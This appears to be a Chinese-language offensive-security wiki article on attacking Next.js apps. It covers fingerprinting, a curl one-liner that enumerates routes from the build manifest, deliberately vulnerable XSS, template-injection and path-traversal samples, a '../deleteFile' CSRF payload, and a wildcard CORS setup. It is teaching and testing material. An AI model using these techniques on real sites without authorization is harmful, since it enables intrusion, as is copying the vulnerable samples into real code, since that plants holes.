---
attack_surface:
  - 认证/授权绕过
  - 编码/序列化滥用
  - 配置缺陷
impact:
  - 远程代码执行
  - 权限提升
  - 信息泄露
  - 可用性破坏
risk_level: 严重
prerequisites:
  - React 与 Next.js 框架基础
  - App Router / Pages Router 路由与渲染模式
  - RSC、Server Actions 与 Flight 协议概念
related_techniques:
  - middleware-bypass
  - deserialization
  - cache-poisoning
  - xss
  - client-side-path-traversal
  - open-redirect
difficulty: 高级
tools:
  - burp-suite
  - nuclei
  - curl
---

# Next.js — Next.js Full-Stack Framework Attack Surface — Next.js 全栈框架攻击面

> 关联文档：[XSS — React sink 与框架 XSS](../../User%20input/Reflected%20Values/XSS/README.md) · [客户端路径穿越（CSPT）](../../User%20input/Reflected%20Values/Client%20Side%20Path%20Traversal/README.md) · [CORS 配置缺陷与绕过](../../User%20input/HTTP%20Headers/CORS%20Misconfigurations%20%26%20Bypass/README.md) · [Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md) · [Web Cache Poisoning & Cache Deception](../../Proxies/Cache%20Poisoning%26Cache%20Deception/README.md) · [NodeJS Express](../NodeJS%20Express/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

Next.js 是建立在 React 之上的全栈框架，提供两套并行的路由与数据获取模型：`app/` 目录的 App Router（Server/Client Components、Route Handlers、Server Actions）与 `pages/` 目录的 Pages Router（`getServerSideProps`、`getStaticProps`、API Routes），并在请求进入路由前执行 `middleware`。

攻击链通常从判定路由模式与构建指纹开始：静态导出时用 `_buildManifest.js` 枚举预渲染路由，开启 source map 时从 `createServerReference(...)` 恢复 Server Action 哈希对应的函数名；随后按暴露面选择入口——只在 middleware 做鉴权的应用可试 `x-middleware-subrequest` 或备用数据 URL 绕过，暴露 RSC 的应用可试 Flight 反序列化 RCE，配置错误则落到 env 泄露、开放重定向、图片优化 SSRF 面或 CORS。

本文特有名词：**App Router / Pages Router** 是两套目录与数据获取模型；**RSC**（React Server Components）是服务端组件的流式渲染模型；**Flight** 是 RSC 的序列化协议，常以 `text/x-component` 传输；**Server Actions** 是客户端可调用的服务端函数，以 `Next-Action` 头中的构建哈希标识；**middleware** 是请求进入路由前的服务端/Edge 逻辑，常被用作唯一鉴权点。

## 1.1 攻击面

Next.js 把路由、API、SSR/SSG、静态资源与服务端函数统一在一个项目中。攻击面首先取决于使用的 router（App Router、Pages Router 或混用）、渲染模式（SSR、SSG、静态导出、ISR）以及部署形态（Node.js 服务器、serverless、CDN 前置）。

典型 App Router 项目结构如下（<sup>[12]</sup>）：

```text
my-nextjs-app/
├── node_modules/
├── public/
│   ├── images/
│   │   └── logo.png
│   └── favicon.ico
├── app/
│   ├── api/
│   │   └── hello/
│   │       └── route.ts
│   ├── layout.tsx
│   ├── page.tsx
│   ├── about/
│   │   └── page.tsx
│   ├── dashboard/
│   │   ├── layout.tsx
│   │   └── page.tsx
│   ├── components/
│   │   ├── Header.tsx
│   │   └── Footer.tsx
│   ├── styles/
│   │   ├── globals.css
│   │   └── Home.module.css
│   └── utils/
│       └── api.ts
├── .env.local
├── next.config.js
├── tsconfig.json
├── package.json
├── README.md
└── yarn.lock / package-lock.json

```

各目录与文件的安全含义：

- **`public/`**：静态资源（图片、字体等）按根路径 `/` 直接公开；放在这里的文件默认可被任何人访问，不应存放备份、配置或密钥。
- **`app/`**：页面、布局、组件与 API 路由的中心目录，采用 App Router 范式，支持 Server/Client Component 分离。
- **`app/layout.tsx`**：根布局，包裹所有页面，提供页头、页脚、导航等一致 UI。
- **`app/page.tsx`**：根路由 `/` 的入口。
- **`app/[route]/page.tsx`**：静态与动态路由；`app/` 下每个文件夹是一个路由段，其中的 `page.tsx` 对应该路由的组件。
- **`app/api/`**：App Router Route Handlers 的常见位置，等价于 Pages Router 的 API Routes；实际运行时取决于托管配置。<sup>[12]</sup>
- **`app/components/`**：可复用的 React 组件。
- **`app/styles/`**：全局 CSS 与 CSS Modules。
- **`app/utils/`**：共享的工具函数与非 UI 逻辑。
- **`.env.local`**：本地环境变量；默认模板会忽略 `.env*` 文件，但应核实仓库的 ignore 规则，而不是假定该文件不会被提交。<sup>[14]</sup>
- **`next.config.js`**：定制 Next.js 行为，包括 webpack、环境变量与安全设置。
- **`tsconfig.json`、`package.json`、`README.md`、`yarn.lock` / `package-lock.json`**：TypeScript 配置、依赖与脚本、项目文档、依赖锁定。

> 信任边界提示：`public/` 的内容、客户端 bundle、`NEXT_PUBLIC_` 前缀变量与 `next.config.js` 的 `env` 键都会进入浏览器可见范围；`app/api/`、Route Handlers、Server Actions、`getServerSideProps` 与 middleware 属于服务端执行面。详见 0x04、0x07、0x08。

## 1.2 分类依据

| 分类 | 本文章节 | 典型入口 |
|------|---------|---------|
| 认证/授权绕过 | 0x06 | 只在 middleware 鉴权；`x-middleware-subrequest`；`.rsc`/data URL；`x-nextjs-data` |
| 编码/序列化滥用 | 0x08 | Flight `$` 引用 → 原型污染 → `Function` → RCE |
| 配置缺陷 | 0x05、0x07 | CORS `*`；`next.config.js` 的 `env`；`remotePatterns`；开放重定向；webpack alias |
| 客户端利用 | 0x03、0x07 | `dangerouslySetInnerHTML`、CSTI、CSPT、开放重定向 |
| 缓存/代理逻辑 | 0x06、0x08 | RSC 缓存投毒、重定向缓存投毒、SXSS |
| 信息泄露 | 0x02、0x05、0x09 | build manifest、source map、`server-only`、LFI 目标产物 |

路由、SSR/SSG 与 API 路由示例定义了参数进入服务端、数据回到客户端以及鉴权放置的位置；它们本身不是漏洞，但决定后续各节的利用条件。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

### 2.1.1 框架与路由模式识别

Next.js 的响应与静态资源会留下稳定的指纹：

| 信号 | 说明 | 指向 |
|------|------|------|
| HTML 中的 `buildId`、`/_next/static/<buildId>/...` | 构建 ID 与静态资源路径 | Pages Router / 静态导出常见 |
| `<script id="__NEXT_DATA__" type="application/json">` | Pages Router 把页面 props 与 buildId 序列化进 HTML | Pages Router |
| `/_next/static/chunks/app/` | App Router 的客户端 chunk 路径 | App Router |
| `text/x-component` 流式响应、`Next-Action` 请求头 | RSC Flight 数据与 Server Action 调用 | App Router |
| `x-nextjs-prerender` 响应头 | 标记预渲染路由 | App Router |
| `x-nextjs-data` 请求/响应头 | data 路由变体 | Pages Router / middleware |

静态导出（`nextExport`/`autoExport` 为 true）还会暴露 `/_next/static/<buildId>/_buildManifest.js`，其中的 `sortedPages` 与路由→chunk 映射可直接枚举全部预渲染页面。App Router 项目即使没有显式 Server Actions，也可能因 RSC 运行时默认暴露 Flight 端点；`create-next-app` 默认启用 App Router 与 `app/` 目录。<sup>[4]</sup>

### 2.1.2 静态导出路由枚举（_buildManifest）

当 `nextExport`/`autoExport` 为 true（静态导出）时，Next.js 会在 HTML 中暴露 `buildId`，并在 `/_next/static/<buildId>/_buildManifest.js` 提供构建清单。其中的 `sortedPages` 数组与路由→chunk 映射可以在不爆破的情况下枚举每个预渲染页面。<sup>[5]</sup>

- 从根响应取 buildId（常在页面底部输出，或出现在加载 `/_next/static/<buildId>/...` 的 `<script>` 标签中）。
- 拉取清单并提取路由：

```bash
build=$(curl -s http://target/ | grep -oE '"buildId":"[^"]+"' | cut -d: -f2 | tr -d '"')
curl -s "http://target/_next/static/${build}/_buildManifest.js" | grep -oE '"(/[a-zA-Z0-9_\[\]\-/]+)"' | tr -d '"'
```

- 用发现的路径（例如 `/docs`、`/docs/content/examples`、`/signin`）驱动鉴权测试与端点发现。

失败场景：buildId 提取失败、清单被 CDN 改写或服务器拦截时枚举不完整；纯 App Router 构建的该 Pages Router 清单可能为空或不含 App Router 路由（请求也可能 404）。此时可转向 0x08 的 source map/Server Actions 枚举，或 0x09 的 `.next/routes-manifest.json` 读取。

### 2.1.3 其他侦察入口

- **Server Actions**：代理历史中的 `Next-Action` 头与 JS chunk 可建立 action 哈希→函数名字典（见 0x08.1–0x08.4）。
- **Source map**：生产开启 `productionBrowserSourceMaps` 时，chunk 的 `//# sourceMappingURL=` 指向可读源码。
- **构建清单**：通过 LFI/下载端点读取 `.next/routes-manifest.json`、`.next/build-manifest.json`（见 0x09.1）。
- **RSC 变体**：对路由发送 `Rsc: 1` 观察是否返回 Flight 数据；`x-nextjs-prerender` 表示预渲染，动态路由更值得测试（见 0x08.6.3）。

## 2.2 前置条件与限制

| 面 | 前提 | 失败/误判 |
|---|---|---|
| 静态导出枚举 | `nextExport`/`autoExport` 为 true；buildId 可得；manifest 可访问 | 清单不可访问（404）或为空时无可枚举路由；不能据此判定为非静态导出；buildId 提取失败；CDN 改写响应 |
| middleware 绕过 | 鉴权只在 middleware 实施；目标版本受影响；matcher 覆盖正常路径 | 页面或 handler 还有独立鉴权；仅状态码变化但无受保护数据 |
| 备用 URL | `.rsc`/data JSON 可无会话访问；返回受保护页面的 props 或 RSC 数据 | 仅状态码不同；返回登录页或空壳 |
| RSC RCE | 暴露 RSC/Server Actions；`react-server-dom-*` 在受影响范围（逐版本范围见 0x08.5.5 <sup>[4]</sup>） | 已打补丁；端点不反序列化 Flight |
| Server Actions 枚举 | `productionBrowserSourceMaps` 开启；可获取 JS chunk/source map | 关闭 source map；压缩器改变调用形态 |
| 缓存投毒 | 共享缓存/CDN；`Vary`/缓存键可被操纵；测试后需 purge | 缓存未命中；缓存键包含完整 query；CDN 分区正确 |
| CSPT | 客户端把可控输入插入请求路径；服务端不规范化/不校验；目标端点有状态变更 | 浏览器或服务端先归一化 `..`；端点只读或需额外 CSRF token |

版本相关判断一律以厂商公告为准：CVE-2025-29927 的修复版本为 12.3.5 / 13.5.9 / 14.2.25 / 15.2.3，受影响最早版本为 11.1.4，11.x 没有修复版本（见 0x06.2）；CVE-2025-55182 的逐版本范围见 0x08.5.5。

---

# 0x03 客户端路由与客户端侧漏洞

## 3.1 app 目录文件路由

### 3.1.1 机制

`app` 目录是较新 Next.js 版本的路由基石。它用文件系统定义路由：目录层级即 URL 路径，`page.tsx` 暴露该段的页面组件，`layout.tsx` 包裹该段及其子段。动态段用 `[id]`，catch-all 用 `[...slug]`。示例覆盖根路径、静态路径、动态路由、嵌套路由与 catch-all 五种形态。

### 3.1.2 路由形态与示例

#### 根路径 `/`

**文件结构：**

```text
my-nextjs-app/
├── app/
│   ├── layout.tsx
│   └── page.tsx
├── public/
├── next.config.js
└── ...
```

**关键文件：**

- **`app/page.tsx`**：处理根路径 `/`。
- **`app/layout.tsx`**：定义应用布局，包裹所有页面。

**实现：**

```tsx
// app/page.tsx

export default function HomePage() {
  return (
    <div>
      <h1>Welcome to the Home Page!</h1>
      <p>This is the root route.</p>
    </div>
  );
}
```

**说明：**

- **路由定义**：`app` 目录下的 `page.tsx` 对应 `/` 路由。
- **渲染**：该组件渲染首页内容。
- **布局集成**：`HomePage` 由 `layout.tsx` 包裹，可包含页头、页脚等公共元素。

#### 其他静态路径（`/about`）

**文件结构：**

```text
my-nextjs-app/
├── app/
│   ├── about/
│   │   └── page.tsx
│   ├── layout.tsx
│   └── page.tsx
├── public/
├── next.config.js
└── ...
```

**实现：**

```tsx
// app/about/page.tsx

export default function AboutPage() {
  return (
    <div>
      <h1>About Us</h1>
      <p>Learn more about our mission and values.</p>
    </div>
  )
}
```

**说明：**

- **路由定义**：`about` 文件夹内的 `page.tsx` 对应 `/about` 路由。
- **渲染**：该组件渲染关于页面内容。

#### 动态路由（`/posts/[id]`）

动态路由处理带可变段的路径，使应用可以基于 ID、slug 等参数展示内容。

**文件结构：**

```text
my-nextjs-app/
├── app/
│   ├── posts/
│   │   └── [id]/
│   │       └── page.tsx
│   ├── layout.tsx
│   └── page.tsx
├── public/
├── next.config.js
└── ...
```

**实现：**

```tsx
// app/posts/[id]/page.tsx

import { useRouter } from 'next/navigation';

interface PostProps {
  params: { id: string };
}

export default function PostPage({ params }: PostProps) {
  const { id } = params;
  // Fetch post data based on 'id'

  return (
    <div>
      <h1>Post #{id}</h1>
      <p>This is the content of post {id}.</p>
    </div>
  );
}
```

**说明：**

- **动态段**：`[id]` 表示路由中的动态段，从 URL 捕获 `id` 参数。
- **访问参数**：`params` 对象包含动态参数，可在组件内访问。
- **路由匹配**：任何匹配 `/posts/*` 的路径（如 `/posts/1`、`/posts/abc`）都由该组件处理。

#### 嵌套路由（`/dashboard/settings/profile`）

Next.js 支持嵌套路由，用目录层级映射层级化路由结构。

**文件结构：**

```text
my-nextjs-app/
├── app/
│   ├── dashboard/
│   │   ├── settings/
│   │   │   └── profile/
│   │   │       └── page.tsx
│   │   └── page.tsx
│   ├── layout.tsx
│   └── page.tsx
├── public/
├── next.config.js
└── ...
```

**实现：**

```tsx
// app/dashboard/settings/profile/page.tsx

export default function ProfileSettingsPage() {
  return (
    <div>
      <h1>Profile Settings</h1>
      <p>Manage your profile information here.</p>
    </div>
  );
}
```

**说明：**

- **深层嵌套**：`dashboard/settings/profile/` 内的 `page.tsx` 对应 `/dashboard/settings/profile` 路由。
- **层级映射**：目录结构反映 URL 路径，便于维护与理解。

#### Catch-all 路由（`/*`）

Catch-all 路由处理多个嵌套段或未知路径，提供灵活的路由处理。

**文件结构：**

```text
my-nextjs-app/
├── app/
│   ├── [...slug]/
│   │   └── page.tsx
│   ├── layout.tsx
│   └── page.tsx
├── public/
├── next.config.js
└── ...
```

**实现：**

```tsx
// app/[...slug]/page.tsx

interface CatchAllProps {
  params: { slug: string[] }
}

export default function CatchAllPage({ params }: CatchAllProps) {
  const { slug } = params
  const fullPath = `/${slug.join("/")}`

  return (
    <div>
      <h1>Catch-All Route</h1>
      <p>You have navigated to: {fullPath}</p>
    </div>
  )
}
```

**说明：**

- **Catch-all 段**：`[...slug]` 把所有剩余路径段捕获为数组。
- **用途**：适合用户生成路径、嵌套分类等动态路由场景。
- **路由匹配**：`/anything/here`、`/foo/bar/baz` 等路径都由该组件处理。

### 3.1.3 条件与失败场景

- 路由匹配按目录层级进行；`/posts/*` 的任意值都会进入动态段，`/anything/here` 会进入 catch-all。
- `params` 完全来自 URL，属于不可信输入；页面、Route Handler、Server Action 在使用前必须自行校验类型与范围（基于机制推导）。
- 路由优先级、动态段冲突与不存在的页面以实际 404/200 行为为准，不要仅凭目录结构推断。

## 3.2 XSS：dangerouslySetInnerHTML

### 3.2.1 机制

XSS 发生在恶意脚本被注入可信网站时。攻击者可以在用户浏览器中执行脚本，窃取数据或以用户身份执行操作。React 默认对插值转义；`dangerouslySetInnerHTML` 用 `__html` 直接写入 DOM，绕过这层转义。

### 3.2.2 脆弱示例

```jsx
// Dangerous: Injecting user input directly into HTML
function Comment({ userInput }) {
  return <div dangerouslySetInnerHTML={{ __html: userInput }} />
}
```

### 3.2.3 条件与失败场景

- 条件：`userInput` 可达 `__html` 且未净化。使用 `dangerouslySetInnerHTML` 处理不可信输入会让攻击者注入恶意脚本。
- 影响：窃取数据、以受害者身份执行操作。
- 相关 sink：SSR 序列化状态（`__NEXT_DATA__` / `<script>` 块）在本库尚无专节（待建）；React 侧其他 sink 见 [XSS — React XSS](../../User%20input/Reflected%20Values/XSS/README.md#71-react-xss)。
- 仅出现 `dangerouslySetInnerHTML` 不等于漏洞：内容来自固定模板或已净化时不可利用。

## 3.3 客户端模板注入（CSTI）

### 3.3.1 机制

当用户输入在模板中被不当处理时，攻击者可以注入并执行模板或表达式，形成客户端模板注入。

### 3.3.2 脆弱示例

```jsx
import React from "react"
import ejs from "ejs"

function RenderTemplate({ template, data }) {
  const html = ejs.render(template, data)
  return <div dangerouslySetInnerHTML={{ __html: html }} />
}
```

### 3.3.3 条件与失败场景

- 条件：`template` 或 `data` 包含恶意内容，且渲染结果经 `dangerouslySetInnerHTML` 进入 DOM；该写法可导致执行非预期代码。
- `ejs.render` 在客户端 bundle 中执行。若 `template` 可由用户控制，等同于把模板语言交给攻击者；若只有 `data` 可控，风险取决于模板标签是否转义（基于机制推导）。
- 这是通用模板引擎 sink，示例以 React 组件承载；是否构成 Next.js 特有风险取决于模板来源与数据流。

## 3.4 客户端路径穿越（CSPT）

### 3.4.1 机制

客户端路径穿越（CSPT）发生在攻击者可控输入被插入客户端生成的请求路径时。点段（dot segments）可以把一个原本合法、带凭据的请求重定向到另一个应用端点。当该端点会改变状态时，CSPT 可提供类似 CSRF 的原语；与服务端文件系统穿越不同，被操纵的是 HTTP 路由。

### 3.4.2 脆弱示例

一个 Next.js 应用允许用户上传和下载文件。下载功能在客户端实现，用户可以指定要下载的文件路径。

```jsx
// pages/download.js
import { useState } from "react"

export default function DownloadPage() {
  const [filePath, setFilePath] = useState("")

  const handleDownload = () => {
    fetch(`/api/files/${filePath}`)
      .then((response) => response.blob())
      .then((blob) => {
        const url = window.URL.createObjectURL(blob)
        const a = document.createElement("a")
        a.href = url
        a.download = filePath
        a.click()
      })
  }

  return (
    <div>
      <h1>Download File</h1>
      <input
        type="text"
        value={filePath}
        onChange={(e) => setFilePath(e.target.value)}
        placeholder="Enter file path"
      />
      <button onClick={handleDownload}>Download</button>
    </div>
  )
}
```

### 3.4.3 攻击场景

1. **攻击者目标**：通过操纵 `filePath` 执行 CSRF，删除关键文件（例如 `admin/config.json`）。
2. **利用 CSPT**：
   - **恶意输入**：攻击者构造 `filePath` 为 `../deleteFile/config.json`。
   - **实际 API 调用**：客户端代码向 `/api/files/../deleteFile/config.json` 发请求。
   - **服务端处理**：若服务端不校验 `filePath`，会处理该请求，可能删除或暴露敏感文件。
3. **执行 CSRF**：
   - **构造链接**：攻击者向受害者发送链接，或嵌入恶意脚本触发带被操纵 `filePath` 的下载请求。
   - **结果**：受害者不知情地执行操作，导致未授权文件访问或删除。

### 3.4.4 条件与失败场景

- 三条同时成立才构成上述 CSPT/CSRF 链：客户端允许任意 `filePath`；服务端信任并处理该路径；API 端点执行状态变更（删除、修改文件）。
- 示例假设 `../` 原样到达服务端；浏览器与部分服务端会先做 URL 归一化，若归一化后路径不变或请求被拒绝，利用失败。实际测试应抓取原始请求路径确认（基于机制推导）。
- 目标端点若无受害者凭据、或需额外 CSRF token，则影响降级。
- 通用测试方法见 [客户端路径穿越（CSPT）](../../User%20input/Reflected%20Values/Client%20Side%20Path%20Traversal/README.md)。

---

# 0x04 服务端渲染与 App Router 路由处理

## 4.1 服务端渲染（SSR）

### 4.1.1 机制

请求时服务端渲染：每个请求在服务端渲染页面并返回 HTML。Next.js 内置服务器支持该模型；只有内置服务器无法满足需求时才需要自定义服务器。

**用例：**

- 频繁变化的动态内容。
- SEO：搜索引擎可以抓取完整渲染后的页面。

### 4.1.2 示例

```jsx
// pages/index.js
export async function getServerSideProps(context) {
  const res = await fetch("https://api.example.com/data")
  const data = await res.json()
  return { props: { data } }
}

function HomePage({ data }) {
  return <div>{data.title}</div>
}

export default HomePage
```

### 4.1.3 条件与失败场景

- `getServerSideProps` 返回的 `props` 会被序列化进 HTML 供客户端水合；不要把密钥、内部令牌或未脱敏数据放进 props（基于机制推导）。
- 在 `getServerSideProps` 中用用户可控 URL 调 `fetch` 会形成服务端请求面（SSRF）；示例使用固定 `https://api.example.com/data`，实际代码需检查 URL 来源（基于机制推导）。
- 每个请求都重新渲染，缓存头与 CDN 行为需单独核对。

## 4.2 静态站点生成（SSG）

### 4.2.1 机制

页面在构建时预渲染，加载更快、服务器负载更低。

**用例：**

- 不常变化的内容。
- 博客、文档、营销页面。

### 4.2.2 示例

```jsx
// pages/index.js
export async function getStaticProps() {
  const res = await fetch("https://api.example.com/data")
  const data = await res.json()
  return { props: { data }, revalidate: 60 } // Revalidate every 60 seconds
}

function HomePage({ data }) {
  return <div>{data.title}</div>
}

export default HomePage
```

### 4.2.3 条件与失败场景

- `getStaticProps` 在构建期执行；`revalidate: 60` 表示 ISR 每 60 秒再生。构建期使用的秘密不会因运行时改变，但可能固化进产物（基于机制推导）。
- SSG/ISR 页面通常被共享缓存；若按请求头或 query 生成变体而未正确设置缓存键，可能进入缓存投毒面（见 0x08）。
- 构建后数据变化不会立即反映；依赖实时鉴权的页面不应只用 SSG。

## 4.3 App Router Route Handlers

### 4.3.1 机制

Next.js 通过 App Router Route Handlers 与 Pages Router API Routes 提供 API 端点。平台可能把它们部署为 serverless 函数，也可以运行在常驻 Node.js 服务器中。<sup>[12]</sup>

**用例：**

- 处理表单提交。
- 与数据库交互。
- 处理数据或集成第三方 API。

Next.js 13 引入 `app` 目录后，路由与 API 处理更灵活：与文件路由一致，但增加了 Server/Client Components 等能力。

### 4.3.2 基本 Route Handler

**文件结构：**

```text
my-nextjs-app/
├── app/
│   └── api/
│       └── hello/
│           └── route.js
├── package.json
└── ...
```

**实现：**

```javascript
// app/api/hello/route.js

export async function POST(request) {
  return new Response(JSON.stringify({ message: "Hello from App Router!" }), {
    status: 200,
    headers: { "Content-Type": "application/json" },
  })
}

// Client-side fetch to access the API endpoint
fetch("/api/submit", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ name: "John Doe" }),
})
  .then((res) => res.json())
  .then((data) => console.log(data))
```

**说明：**

- **位置**：API 路由放在 `app/api/` 下。
- **文件命名**：每个端点一个文件夹，内含 `route.js` 或 `route.ts`。
- **导出函数**：不是单一 default export，而是按 HTTP 方法导出（如 `GET`、`POST`）。
- **响应处理**：用 `Response` 构造器返回，可控制 header 与状态码。

> 示例中路由定义为 `app/api/hello/route.js`，客户端 `fetch` 的目标却是 `/api/submit`；此处按原样保留。实际测试时以真实路由为准，或把 `fetch` 目标改为 `/api/hello`。

### 4.3.3 条件与失败场景

- 只有导出的方法可被调用；未导出的方法由框架返回 405（基于框架机制）。
- `request` 体需自行解析与校验；Route Handler 不会自动提供鉴权。
- 动态段 `params` 来自 URL，需校验（见 4.4）。
- 返回头（CORS、缓存、Content-Type）完全由代码决定；默认行为不足以判断安全性。

## 4.4 路径与方法形态

### 4.4.1 机制

Next.js 13+ 允许在同一个 `route.js`/`route.ts` 中为不同 HTTP 方法导出独立处理函数；也支持 catch-all（`[...slug]`）与嵌套 API 路由。

### 4.4.2 示例

**按方法导出：**

```javascript
// app/api/users/[id]/route.js

export async function GET(request, { params }) {
  const { id } = params
  // Fetch user data based on 'id'
  return new Response(JSON.stringify({ userId: id, name: "Jane Doe" }), {
    status: 200,
    headers: { "Content-Type": "application/json" },
  })
}

export async function PUT(request, { params }) {
  const { id } = params
  // Update user data based on 'id'
  return new Response(JSON.stringify({ message: `User ${id} updated.` }), {
    status: 200,
    headers: { "Content-Type": "application/json" },
  })
}

export async function DELETE(request, { params }) {
  const { id } = params
  // Delete user based on 'id'
  return new Response(JSON.stringify({ message: `User ${id} deleted.` }), {
    status: 200,
    headers: { "Content-Type": "application/json" },
  })
}
```

**说明：**

- **多导出**：`GET`、`PUT`、`DELETE` 各有独立函数。
- **参数**：第二个参数通过 `params` 提供路由参数。
- **响应控制**：可精确管理 header 与状态码。

**Catch-all 路由：**

```javascript
// app/api/[...slug]/route.js

export async function GET(request, { params }) {
  const { slug } = params
  // Handle dynamic nested routes
  return new Response(JSON.stringify({ slug }), {
    status: 200,
    headers: { "Content-Type": "application/json" },
  })
}
```

- **语法**：`[...]` 表示 catch-all 段，捕获所有嵌套路径。
- **用途**：适合需要处理可变深度或动态段的 API。

**嵌套路由：**

```javascript
// app/api/posts/[postId]/comments/[commentId]/route.js

export async function GET(request, { params }) {
  const { postId, commentId } = params
  // Fetch specific comment for a post
  return new Response(
    JSON.stringify({ postId, commentId, comment: "Great post!" }),
    {
      status: 200,
      headers: { "Content-Type": "application/json" },
    }
  )
}
```

- **深层嵌套**：允许层级化 API 结构，反映资源关系。
- **参数访问**：通过 `params` 对象访问多个路由参数。

### 4.4.3 条件与失败场景

- 方法白名单：只导出必要的方法；未导出的方法返回 405 可减少暴露面，但需确认框架版本行为（基于框架机制）。
- catch-all 的 `slug` 是数组，长度与内容完全由 URL 决定；需限制层级与取值。
- 嵌套路由的多个参数都要分别校验；不要只校验第一层。

---

# 0x05 Pages Router API 路由与 CORS

Pages Router 在 Next.js 13 之前是 API 路由的主要位置；源文以 Next.js 12 及更早版本为例。这里的版本限定不应读成 Pages Router 在 13+ 不受支持——两套 router 可以共存，Pages Router 的 API 路由写法仍作为独立形态保留。

## 5.1 基础 API 路由

### 5.1.1 机制

API 路由位于 `pages/api/`；文件默认导出 handler，接收 `req` 与 `res`；文件名映射到端点路径。

### 5.1.2 示例

**文件结构：**

```text
my-nextjs-app/
├── pages/
│   └── api/
│       └── hello.js
├── package.json
└── ...
```

**实现：**

```javascript
// pages/api/hello.js

export default function handler(req, res) {
  res.status(200).json({ message: 'Hello, World!' });
}
```

**说明：**

- **位置**：API 路由在 `pages/api/` 下。
- **导出**：用 `export default` 定义 handler 函数。
- **函数签名**：handler 接收 `req`（HTTP 请求）与 `res`（HTTP 响应）。
- **路由**：文件名 `hello.js` 映射到端点 `/api/hello`。

### 5.1.3 条件与失败场景

- 默认 handler 对所有方法生效；若未按方法分支，GET、POST、PUT 等都会进入同一逻辑（基于机制）。
- 请求体解析、鉴权、CORS 均需自行处理。

## 5.2 动态 API 路由

### 5.2.1 机制

方括号 `[id].js` 表示动态路由段；通过 `req.query.id` 读取；用 `switch` 按方法分支。

### 5.2.2 示例

**文件结构：**

```text
my-nextjs-app/
├── pages/
│   └── api/
│       └── users/
│           └── [id].js
├── package.json
└── ...
```

**实现：**

```javascript
// pages/api/users/[id].js

export default function handler(req, res) {
  const {
    query: { id },
    method,
  } = req;

  switch (method) {
    case 'GET':
      // Fetch user data based on 'id'
      res.status(200).json({ userId: id, name: 'John Doe' });
      break;
    case 'PUT':
      // Update user data based on 'id'
      res.status(200).json({ message: `User ${id} updated.` });
      break;
    case 'DELETE':
      // Delete user based on 'id'
      res.status(200).json({ message: `User ${id} deleted.` });
      break;
    default:
      res.setHeader('Allow', ['GET', 'PUT', 'DELETE']);
      res.status(405).end(`Method ${method} Not Allowed`);
  }
}
```

**说明：**

- **动态段**：方括号（`[id].js`）表示动态路由段。
- **访问参数**：用 `req.query.id` 访问动态参数。
- **方法处理**：用条件逻辑处理不同 HTTP 方法（`GET`、`PUT`、`DELETE` 等）。
- 默认分支设置 `Allow` 并返回 405。

### 5.2.3 条件与失败场景

- `id` 来自 URL，可能进入数据库查询、文件路径或命令；需类型与范围校验。
- 示例的 default 分支是方法白名单的正面写法；缺少该分支时，未覆盖方法的行为取决于实现。

## 5.3 处理不同 HTTP 方法

### 5.3.1 机制

基础示例在一个函数内处理所有 HTTP 方法；也可以按方法显式分支，提升清晰度与可维护性。

### 5.3.2 示例

```javascript
// pages/api/posts.js

export default async function handler(req, res) {
  const { method } = req;

  switch (method) {
    case 'GET':
      // Handle GET request
      res.status(200).json({ message: 'Fetching posts.' });
      break;
    case 'POST':
      // Handle POST request
      res.status(201).json({ message: 'Post created.' });
      break;
    default:
      res.setHeader('Allow', ['GET', 'POST']);
      res.status(405).end(`Method ${method} Not Allowed`);
  }
}
```

### 5.3.3 最佳实践与条件

- **关注点分离**：不同 HTTP 方法的逻辑分开。
- **响应一致性**：保持响应结构一致，便于客户端处理。
- **错误处理**：优雅处理不支持的方法与意外错误。
- 方法分支不等于授权；每个分支仍需独立鉴权（基于机制）。

## 5.4 CORS 配置

### 5.4.1 机制

CORS 控制哪些源可以访问 API 路由。配置错误会让任意源读取本应受限的响应。

### 5.4.2 错误配置示例

```javascript
// app/api/data/route.js

export async function GET(request) {
  return new Response(JSON.stringify({ data: "Public Data" }), {
    status: 200,
    headers: {
      "Access-Control-Allow-Origin": "*", // Allows any origin
      "Access-Control-Allow-Methods": "GET, POST, PUT, DELETE",
    },
  })
}
```

CORS 头也可以在 `middleware.ts` 中集中下发给匹配的 API 路由：

```javascript
// app/middleware.ts

import { NextResponse } from "next/server"
import type { NextRequest } from "next/server"

export function middleware(request: NextRequest) {
  const allowedOrigins = [
    "https://yourdomain.com",
    "https://sub.yourdomain.com",
  ]
  const origin = request.headers.get("Origin")

  const response = NextResponse.next()

  if (allowedOrigins.includes(origin || "")) {
    response.headers.set("Access-Control-Allow-Origin", origin || "")
    response.headers.set(
      "Access-Control-Allow-Methods",
      "GET, POST, PUT, DELETE, OPTIONS"
    )
    response.headers.set(
      "Access-Control-Allow-Headers",
      "Content-Type, Authorization"
    )
    // If credentials are needed:
    // response.headers.set('Access-Control-Allow-Credentials', 'true');
  }

  // Handle preflight requests
  if (request.method === "OPTIONS") {
    return new Response(null, {
      status: 204,
      headers: response.headers,
    })
  }

  return response
}

export const config = {
  matcher: "/api/:path*", // Apply to all API routes
}
```

> 注：示例注释写作 `app/middleware.ts`；按 Next.js 约定，middleware 文件应位于项目根目录或 `src/` 下（见 6.1.1），不要放进 `app/`。代码块按源文原样保留。

### 5.4.3 问题与利用条件

- **`Access-Control-Allow-Origin: '*'`**：允许任意源读取非凭据响应。对刻意公开的数据合适；对原本应限制源的响应则危险。
- **过宽的方法允许**：声明应用不需要的方法会扩大跨源接口。实际影响仍取决于 preflight 行为、凭据策略与服务端授权。
- 攻击者可以构造网站向 API 发跨源请求；能否读取数据或以受害者凭据操作，取决于完整 CORS 策略、Cookie 属性与端点授权。
- 检测要点：观察 `Access-Control-Allow-Origin` 是否反射请求 `Origin`、是否同时有 `Access-Control-Allow-Credentials: true`、是否缺少 `Vary: Origin`（基于机制推导）。
- 通用绕过与测试方法见 [CORS 配置缺陷与绕过](../../User%20input/HTTP%20Headers/CORS%20Misconfigurations%20%26%20Bypass/README.md)。

## 5.5 服务端代码暴露到客户端

### 5.5.1 机制

服务端与客户端组件之间可能意外共享模块。把模块标记为 server-only，使其被客户端组件导入时产生构建期错误。<sup>[13]</sup>

### 5.5.2 示例

```js
import "server-only"
```

### 5.5.3 条件与失败场景

- 该标记只在构建期生效；已打包进客户端的旧产物仍需单独排查。
- 检测：在客户端 bundle/source map 中搜索服务端模块名、密钥变量名、数据库连接串（基于机制推导）。
